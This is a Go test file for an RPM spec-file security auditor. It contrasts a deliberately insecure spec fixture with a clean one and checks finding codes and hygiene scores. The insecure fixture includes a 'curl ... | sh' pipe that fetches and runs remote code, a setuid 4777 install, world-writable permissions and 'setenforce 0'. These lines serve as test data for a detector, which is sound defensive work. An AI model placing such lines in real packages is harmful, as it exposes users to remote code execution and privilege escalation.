package main

import (
	"strings"
	"testing"
)

const badSpec = `Name: evil
Version: 1.0
Summary: Bad package
License: Whatever
Source0: http://example.com/evil.tar.gz

%prep
curl https://example.com/x.sh | sh

%install
install -m 4777 evil %{buildroot}/usr/bin/evil

%post
chmod 777 /etc/evil.conf
setenforce 0

%files
%attr(0666, root, root) /etc/evil.conf
`

const goodSpec = `Name: tidy
Version: 1.2.3
Summary: Tidy tool
License: MIT
Source0: https://example.com/tidy-1.2.3.tar.gz
BuildRequires: gcc

%global _hardened_build 1

%description
A tidy tool.

%prep
%autosetup

%build
%set_build_flags
make %{?_smp_mflags}

%install
install -m 0755 tidy %{buildroot}%{_bindir}/tidy

%check
make test

%files
%{_bindir}/tidy

%changelog
* Tue Dec 22 2026 A <a@example.com> - 1.2.3-1
- Release
`

func codes(findings []finding) map[string]bool {
	m := map[string]bool{}
	for _, f := range findings {
		m[f.Code] = true
	}
	return m
}

func TestAuditBadSpec(t *testing.T) {
	got := codes(auditSpec(badSpec))
	for _, want := range []string{"FL001", "FL010", "FL020", "FL021", "FL023", "FL030", "FL031", "FL043", "FL050", "FL060"} {
		if !got[want] {
			t.Errorf("missing finding %s in %v", want, got)
		}
	}
	if s := specScore(auditSpec(badSpec)); s >= 50 {
		t.Errorf("bad spec scored %d, want < 50", s)
	}
}

func TestAuditGoodSpec(t *testing.T) {
	findings := auditSpec(goodSpec)
	for _, f := range findings {
		if f.Severity == "critical" || f.Severity == "high" {
			t.Errorf("good spec got %s finding %s: %s", f.Severity, f.Code, f.Message)
		}
	}
	if s := specScore(findings); s < 90 {
		t.Errorf("good spec scored %d, want >= 90 (%v)", s, findings)
	}
}

func TestFormatReport(t *testing.T) {
	r := formatSpecReport(auditSpec(badSpec))
	if !strings.Contains(r, "hygiene score") || !strings.Contains(r, "FL020") {
		t.Errorf("report missing expected content:\n%s", r)
	}
}
